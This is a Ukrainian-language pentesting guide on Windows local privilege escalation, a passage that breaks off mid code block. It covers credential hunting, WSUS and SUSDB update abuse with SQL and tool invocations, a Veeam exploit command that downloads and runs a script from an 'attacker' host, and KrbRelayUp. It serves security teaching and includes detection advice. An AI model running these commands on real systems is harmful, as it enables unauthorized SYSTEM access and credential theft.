# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Підвищення привілеїв у Windows до рівня локального адміністратора

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Найкращий інструмент для пошуку векторів локального підвищення привілеїв у Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

На цій сторінці зібрано загальну методологію підвищення привілеїв у Windows із кількох основоположних посібників.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Практичний процес збору даних також спирається на воркшопи та контрольні списки спільноти.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Історичні матеріали про атаки містять доповідь DerbyCon про підвищення привілеїв у Windows.<sup>[[5]](#references)</sup>

Для стислого огляду скористайтеся [контрольним списком локального підвищення привілеїв](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Основи Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Токени доступу

**Якщо ви не знаєте, що таке токени доступу Windows, перш ніж продовжувати, прочитайте цю сторінку:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL — DACL/SACL/ACE

**Докладніше про ACL — DACL/SACL/ACE — див. на цій сторінці:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Рівні цілісності

**Якщо ви не знаєте, що таке рівні цілісності у Windows, перш ніж продовжувати, прочитайте цю сторінку:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Засоби безпеки Windows

У Windows є різні засоби, які можуть **перешкодити вам збирати дані про систему**, запускати виконувані файли або навіть **виявляти ваші дії**. Перш ніж почати збір даних для підвищення привілеїв, слід **прочитати** цю **сторінку** та **перевірити** усі ці **захисні** **механізми** :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Фізичний доступ також дає змогу перетворити автономне редагування UEFI NVRAM на ланцюжок атак із DMA до завантаження системи та зміною вмісту пам’яті Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Захист адміністратора / приховане підвищення привілеїв UIAccess

Процеси UIAccess, запущені через `RAiLaunchAdminProcess`, можна використати для отримання рівня цілісності High без запитів підтвердження, якщо обійти перевірки безпечного шляху AppInfo. Опис спеціального сценарію обходу UIAccess/Admin Protection дивіться тут:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Передавання параметрів реєстру доступності для Secure Desktop можна використати для довільного запису в реєстр із правами SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

У новіших збірках Windows також з’явився шлях локального підвищення привілеїв через **SMB на довільному порту** : автентифікація NTLM із локальними привілеями переспрямовується через повторно використане TCP-з’єднання SMB:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Відомості про систему

Щоб зібрати дані про локальну систему з наявного сеансу PowerShell, див. [Збір даних у Windows за допомогою .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Ці приклади доповнюють наведені нижче перевірки й не запускають окремих виконуваних файлів для збору даних.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Збір даних про версію

Перевірте, чи має ця версія Windows відомі вразливості (також перевірте встановлені оновлення).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Експлойти для різних версій

Цей [сайт](https://msrc.microsoft.com/update-guide/vulnerability) зручний для пошуку докладної інформації про вразливості безпеки Microsoft. У цій базі даних понад 4 700 вразливостей безпеки, що демонструє **величезну поверхню атаки** , яку створює середовище Windows.

**У системі**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas містить watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — збирає дані про збірку ОС, встановлені оновлення та потенційно застосовні рекомендації; перш ніж вважати результат релевантним, перевірте точний продукт і новіші оновлення, що замінюють попередні.

Для локального експлойта, призначеного для певної версії, перевірте **архітектуру запущеного процесу** , а також архітектуру ОС. У 64-розрядній Windows для 32-розрядного процесу діє [перенаправлення файлової системи WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` зазвичай відповідає 32-розрядному системному каталогу, а `%windir%\Sysnative` надає цьому процесу доступ до нативного системного каталогу. 64-розрядний процес не має доступу до цього псевдоніма. Збірка ОС або припущення про відсутнє оновлення KB не доводять можливість експлуатації вразливості; зіставте поточну збірку, встановлене оновлення або оновлення, що його замінює, архітектуру процесу і передумови експлуатації з [бюлетенем безпеки Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) щодо конкретної проблеми.

Приклад пошкодження пам’яті служби див. у матеріалі про [зміщення в кільцевому буфері спільної пам’яті MIDI, якими керує клієнт](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Опубліковані зміщення в стеку стосуються лише перевіреної збірки; отримання прав `LOCAL SERVICE` — це окремий етап від подальшого кроку [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) для отримання прав `SYSTEM`.<sup>[[44]](#references)</sup>

**Локально, використовуючи системну інформацію**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Репозиторії експлойтів на GitHub:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Середовище

Чи збережено в змінних середовища облікові дані або іншу корисну інформацію?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Історія PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Записуваний [профіль PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) — це окрема зачіпка для виконання під час запуску; перш ніж вважати це способом підвищення привілеїв, перевірте, чи справді користувач із вищими привілеями завантажує цей профіль.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Файли транскриптів PowerShell

Дізнайтеся, як увімкнути цю функцію: [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` наведено лише як приклад. [Політика запису транскриптів PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) зазвичай зберігає файли в папці «Документи» кожного користувача, але параметр `OutputDirectory` або команда `Start-Transcript -OutputDirectory` можуть перенаправити файли до спільної або прихованої папки. Перш ніж переглядати транскрипт, перевірте фактичний шлях збереження та ACL файлу: він може містити аргументи команд і їхній результат, зокрема облікові дані. Читабельний транскрипт є зачіпкою лише тоді, коли його вміст розкриває придатні для використання облікові дані з вищими привілеями, а за допомогою цих даних можна ввійти в систему у відповідному контексті.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Журналювання модулів PowerShell

Записуються відомості про виконання конвеєрів PowerShell, зокрема виконані команди, виклики команд і частини сценаріїв. Однак повні відомості про виконання та результати виведення можуть не фіксуватися.

Щоб увімкнути цю функцію, дотримуйтеся вказівок у розділі документації «Файли транскриптів», вибравши **«Журналювання модулів»** замість **«Транскрибування PowerShell»**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Щоб переглянути останні 15 подій у журналах PowerShell, виконайте:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell: **журналювання блоків сценаріїв**

Фіксуються повний перебіг дій і повний вміст виконання сценарію, завдяки чому документується кожен блок коду під час його виконання. Цей процес забезпечує повний аудиторський слід кожної дії, що є цінним для криміналістичного аналізу та дослідження зловмисної поведінки. Документування всіх дій під час виконання дає змогу отримати детальні відомості про процес.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Події журналювання блоків сценаріїв можна знайти в засобі перегляду подій Windows за шляхом: **Журнали програм і служб > Microsoft > Windows > PowerShell > Operational**.\
Щоб переглянути останні 20 подій, скористайтеся командою:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Параметри Інтернету

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Диски

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

У попередніх рекомендаціях ризик було сформульовано так:

Систему можна скомпрометувати, якщо оновлення запитуються через http, а не http**S** .

Кінцева точка WSUS, що використовує HTTP, є приводом перевірити ризик перехоплення метаданих оновлень. Можливість експлуатації також залежить від того, чи використовує клієнт цей сервер WSUS, чи може зловмисник перехоплювати або контролювати його трафік, а також від політики довіри до оновлень і їх установлення на клієнті. Сам URL-адрес не свідчить про можливість виконання коду. [Microsoft рекомендує використовувати TLS для метаданих WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Спершу перевірте, чи використовує мережа WSUS-оновлення без SSL, виконавши в cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Або виконайте в PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Якщо отримаєте одну з таких відповідей:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

І якщо `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` або `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` дорівнює `1`.

У початковому формулюванні застосовність описувалася так:

Тоді **систему можна експлуатувати.** Якщо значення останнього параметра реєстру дорівнює 0, запис WSUS буде проігноровано.

Коли `UseWUServer` дорівнює `1`, Windows Update використовує налаштовану інтранет-службу. Це підтверджує передумову для перехоплення HTTP-трафіку, але не доводить, що перехоплення, прийняття шкідливих оновлень або встановлення з підвищеними привілеями можливі. Якщо значення дорівнює `0`, ця конкретна налаштована кінцева точка WSUS не вибирається цією політикою.

Щоб скористатися цими вразливостями, можна використати такі інструменти: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus) — це озброєні експлойти-скрипти MiTM для впровадження «фальшивих» оновлень у незашифрований SSL-трафік WSUS.

Ознайомтеся з дослідженням тут:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Прочитайте повний звіт тут**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
По суті, саме цю ваду використовує ця помилка:

> Якщо ми можемо змінити проксі-сервер локального користувача, а Windows Updates використовує проксі-сервер, налаштований у параметрах Internet Explorer, то ми можемо локально запустити [PyWSUS](https://github.com/GoSecure/pywsus), перехоплювати власний трафік і виконувати код на нашому пристрої з підвищеними привілеями.
>
> Крім того, оскільки служба WSUS використовує параметри поточного користувача, вона також використовуватиме його сховище сертифікатів. Якщо створити самопідписаний сертифікат для імені вузла WSUS і додати його до сховища сертифікатів поточного користувача, можна буде перехоплювати трафік WSUS як HTTP, так і HTTPS. WSUS не використовує механізмів на кшталт HSTS для реалізації перевірки сертифіката за принципом «довіряти під час першого використання». Якщо користувач довіряє наданому сертифікату, і він має правильне ім’я вузла, служба прийме його.

Скористатися цією вразливістю можна за допомогою інструмента [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (після його оприлюднення).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Оновлення WSUS, контрольовані адміністратором

Існує окремий шлях, якщо поточний обліковий запис має право **публікувати й затверджувати** оновлення на сервері WSUS. Перевірте фактичне членство в групі `WSUS Administrators` на сервері та будь-які делеговані дозволи WSUS, а потім визначте групу клієнтських комп’ютерів, якій буде доставлено затверджене оновлення. [Microsoft вимагає привілеїв адміністратора WSUS для затвердження оновлень](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), а також [документує зв’язок довіри під час публікації](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): клієнти мають довіряти сертифікату підпису, який використовується для локально опублікованого вмісту. Перш ніж вважати це шляхом підвищення привілеїв, переконайтеся, що кандидатне оновлення підписане й прийняте, застосовне до цільового пристрою та встановлюється в контексті з вищими привілеями. Саме лише значення HTTP `WUServer` або назва групи не підтверджують виконання цих умов.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Зловживання власними оновленнями SUSDB: непідписані корисні навантаження через `.txt`/`.esd`

Це порушення межі довіри, відмінне від перехоплення HTTP-з’єднання WSUS: передумовою є достатній доступ до **збережених процедур бази даних WSUS (`SUSDB`)** для публікації та затвердження власного оновлення. Одним із практичних шляхів початкового доступу є ретрансляція облікового запису комп’ютера upstream-сервера WSUS на окремий сервер MSSQL, де розміщено `SUSDB`; точна передумова залежить від розгортання, тому спершу перевірте дозволи `EXECUTE`, а не припускайте наявність прав адміністратора SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Щодо окремого вектора атаки, у якому автентифікацію клієнта WSUS ретранслюють із HTTP/8530 до LDAP, SMB або AD CS, див. [Зловживання HTTP WSUS для ретрансляції NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Перевірка ретрансляції до зовнішньої бази даних і прав на виконання процедур

У розгортаннях, де WSUS використовує зовнішній SQL Server, спочатку перевірте, чи може обліковий запис сервера WSUS автентифікуватися в базі даних і чи доходить ретрансляція NTLM до її прослуховувача. Роль сервера в SQL може надавати доступ до процедур публікації оновлень, навіть якщо прямий запис у таблиці заборонений; невдала команда `UPDATE` для `SUSDB` не доводить, що публікацію заблоковано. Перш ніж намагатися створити власне оновлення, перевірте ефективну ідентичність, членство в ролях і дозволи на процедури в авторизованому сеансі SQL.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Під час відтворення коректних метаданих оновлення корисно вивчити визначення процедур у робочій системі та встановлений файл `SoftwareDistributionPackage.xsd`. Для батьківського пакета та дочірнього корисного навантаження потрібні `UpdateIdentity` (тип фрагмента `1`), `LocalizedProperties` (`4`) і `ExtendedProperties` (`2`); збережіть локальний ідентифікатор редакції, повернутий кожним викликом `spImportUpdate`, і забезпечте узгодженість зв’язку пакета, хешів, розміру, URL-адреси вмісту та редакції. Це робочий процес публікації зі збереженням стану, тому успішний виклик збереженої процедури сам по собі не доводить виконання на боці клієнта.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Створення, призначення цілі й затвердження оновлення

У робочому процесі користувацьких оновлень легітимні процедури WSUS використовуються як обмежений API публікації. Основні переходи стану:<sup>[[38]](#references)</sup>

| Етап | Відповідні збережені процедури |
| --- | --- |
| Імпорт метаданих оновлення | `spImportUpdate` |
| Збереження фрагментів XML для передумов, локалізованих та розширених властивостей | `spSaveXMLFragment` |
| Пов’язування хешу вмісту з URL-адресою під контролем зловмисника | `spSetBatchURL` |
| Перелік/створення групи комп’ютерів і додавання клієнта | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Затвердження встановлення для цієї групи | `spDeployUpdate` з `@actionID = 0` і `@isAssigned = 1` |

Ім’я файлу, хеші, розмір і обробник `CommandLineInstallation` мають узгоджуватися в імпортованих метаданих/фрагментах. Після призначення URL-адреси вмісту та цільової групи остаточне затвердження має приблизно такий вигляд; використовуйте нові ідентифікатори оновлення, групи й розгортання, а не повторно використовуйте GUID із прикладів.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Обхід перевірки підпису через розширення

Зазвичай WSUS відхиляє довільний непідписаний виконуваний вміст. Однак у .NET-шляху `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` `VerifyFile` прапорець перевірки сертифіката встановлюється в false, якщо передане ім’я файлу закінчується на `.txt` або `.esd`; Після цього `CheckCertificateSignature` пропускається, навіть якщо спершу не було доведено, що байти є текстом або справжнім образом ESD. Отже, незмінений PE-файл із назвою, наприклад, `payload.exe.txt` може пройти перевірку вмісту, а згодом його може запустити обробник установлення оновлення з командного рядка. Це помилка плутанини політик і типів, а не підроблення підпису.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Підготовка вмісту та автоматизація, сумісні з BITS

Виклик `spDeployUpdate` змушує WSUS отримати зареєстрований вміст. Сервер-джерело має відповідати вимогам BITS до HTTP: доступного URL недостатньо, оскільки передавання використовує початкову послідовність `HEAD`/`GET` і запити діапазонів байтів. Сервер без підтримки Range спричиняє подію синхронізації WSUS `EventId=364` із повідомленням, що BITS вимагає заголовок протоколу Range.<sup>[[39]](#references)</sup>

Дослідницький PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) генерує SQL-код, потрібний для ланцюжка імпорту/фрагмента/URL/групи/розгортання, містить модифікований клієнт MSSQL для його виконання та постачається з `BitsWebServer.py` для розміщення вмісту. Мінімальний виклик в авторизованій лабораторії:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Виконання без нагляду та збереження повторних спроб

Взаємодія на боці клієнта залежить від політики. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, параметр `4 - Auto download and schedule install`, змушує завантажити й установити схвалене оновлення за налаштованим розкладом, без потреби вручну вибирати його користувачеві. Під час тестування оновлення з корисним навантаженням, яке залишалося в стані помилки/незавершеності, одразу знову пропонувалося після завершення процесу зворотного виклику, тож повторні спроби можуть перетворитися на постійне повторюване виконання; це помітно, оскільки клієнт показує стан помилки оновлення.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Напрями виявлення та посилення захисту

Корисні напрямки перевірки на сервері та клієнті в цьому ланцюжку:<sup>[[39]](#references)</sup>

- Перевіряйте виконання `SUSDB` процедур `spCreateTargetGroup`, `spSetBatchURL` і `spDeployUpdate`; розслідуйте появу нових груп цільових пристроїв, зовнішніх джерел вмісту, корисних навантажень оновлень із розширеннями `.txt`/`.esd` і розгортань, виконаних неочікуваними суб’єктами (особливо обліковими записами, що не є обліковими записами комп’ютерів).
- Перевіряйте `C:\Program Files\Update Services\LogFiles` на наявність `ContentSyncAgent`, `FileVerified`, помилково написаного `FileVerficationFailed` і `EventId=364`; зіставляйте результати перевірки з розширенням корисного навантаження та сигнатурою вмісту, а не довіряйте суфіксу.
- Шукайте повторні збої/спроби встановлення Windows Update, а також запуск PE-файлів або неочікувану активність дочірніх процесів/мережі з вмісту, що має назви з розширеннями `.txt` або `.esd`.
- Якщо це підтримується, вимагайте розширений захист для автентифікації на службі бази даних і обмежте мережевий доступ до бази даних сервером WSUS та авторизованими адміністративними системами. Мінімізуйте права `EXECUTE` на процедурах користувацьких оновлень і проводьте їх аудит.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Сторонні засоби автоматичного оновлення та IPC агентів (локальне підвищення привілеїв)

Багато корпоративних агентів надають локальний IPC-інтерфейс і привілейований канал оновлення. Якщо реєстрацію можна спрямувати на сервер зловмисника, а засіб оновлення довіряє підробленому кореневому центру сертифікації або використовує слабкі перевірки підпису, локальний користувач може передати шкідливий MSI-файл, який служба SYSTEM установить. Дивіться узагальнений метод (на основі ланцюжка Netskope stAgentSvc — CVE-2025-0309) тут:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM через TCP 9401)

Початковий опис для конкретних версій і примітка щодо розвідки були такими:

Veeam B&R < `11.0.1.1261` відкриває локальну службу на **TCP/9401** , яка обробляє контрольовані зловмисником повідомлення, що дає змогу виконувати довільні команди від імені **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Розвідка**: перевірте, чи є прослуховувач і визначте версію, наприклад, за допомогою `netstat -ano | findstr 9401` та `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication і Cloud Connect використовують основну службу резервного копіювання на **TCP/9401 за замовчуванням**. [Рекомендація Veeam](https://www.veeam.com/kb4424) описує неавтентифіковане розкриття зашифрованих облікових даних бази даних конфігурації в межах периметра мережі резервного копіювання; окремий загальнодоступний PoC демонструє шлях до виконання команд від імені **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Служба може прив’язуватися не лише до localhost, тому перевірте її фактичну адресу та PID.

- **Розвідка**: переконайтеся, що TCP/9401 належить `Veeam.Backup.Service.exe`, а потім перевірте встановлений продукт і метадані виправлень. `netstat -ano | findstr 9401` та `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` — це підказки, а не повна перевірка наявності виправлення.
- **Мінімальні виправлені версії**: Veeam указує **11a build 11.0.1.1261 P20230227** і **12 build 12.0.0.1420 P20230223** як перші виправлені випуски; попередні випуски вразливі. Самої чотирикомпонентної версії файлу недостатньо, щоб відрізнити невиправлену базову збірку від пізнішого виправлення з тим самим номером збірки. Перш ніж вважати граничну збірку виправленою, перевірте ідентифікатор виправлення за [історією збірок постачальника](https://www.veeam.com/kb2680).
- **Експлуатація**: помістіть PoC, наприклад `VeeamHax.exe`, разом із потрібними DLL-файлами Veeam в один каталог, а потім запустіть корисне навантаження SYSTEM через локальний сокет:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Служба виконує команду від імені SYSTEM.

Згаданий PoC демонструє виконання команд від імені SYSTEM за наявності додаткових передумов; у рекомендації постачальника описано проблему розкриття облікових даних.

## KrbRelayUp

Початковий опис для середовища зі стандартними параметрами був таким:

У середовищах Windows **із доменом** за певних умов існує вразливість **локального підвищення привілеїв** . Ці умови охоплюють середовища, де **підписування LDAP не примусове** , користувачі мають власні права, що дозволяють налаштовувати **делегування з обмеженням на основі ресурсів (RBCD)** , і можуть створювати комп’ютери в домені. Важливо зазначити, що ці **вимоги** виконуються за **стандартних параметрів**.

Локальна ретрансляція Kerberos може дати змогу перейти від сеансу з нижчими привілеями до привілейованого запису в каталозі, якщо відповідний COM-сервер автентифікується, а ретрансльований суб’єкт має права на цільовий об’єкт. У [документації KrbRelay](https://github.com/cube0x0/KrbRelay) описано записи LDAP як для RBCD, так і для `msDS-KeyCredentialLink` (тіньових облікових даних); KrbRelayUp автоматизує деякі з цих шляхів. Для ланцюжка RBCD потрібні відповідні права на делегування та цільовий об’єкт, а для ланцюжка з тіньовими обліковими даними — права на запис ключових облікових даних і контролер домену, що підтримує шлях автентифікації за сертифікатом. Жоден із цих шляхів не стає доступним лише через членство в домені.

Перевірте політики [підписування LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) і [прив’язування каналу LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) на фактичному контролері домену, ACL об’єкта для ретрансльованого суб’єкта, а також рівні автентифікації та імперсонації вибраного класу COM. Тип входу в систему викликача та контекст облікових даних мають значення: сеанс WinRM може працювати інакше, ніж інтерактивний вхід або вхід із новими обліковими даними. Маршрутизація через брандмауер/OXID і встановлені оновлення також можуть вплинути на результат. Вважайте дозвільну політику або відповідний ACL приводом для перевірки; пасивне перерахування не повинно запускати примусове використання COM, автентифікацію через ретрансляцію чи запис до каталогу. Тіньові облікові дані облікового запису комп’ютера можуть надати квиток комп’ютера і, лише якщо цей обліковий запис має необхідні права на реплікацію каталогу, окремий шлях DCSync.

Знайти **експлойт у** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Докладніше про перебіг атаки див. у [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Якщо** ці 2 параметри реєстру **увімкнено** (значення — **0x1**), користувачі з будь-якими привілеями можуть **встановлювати** (виконувати) файли `*.msi` від імені NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
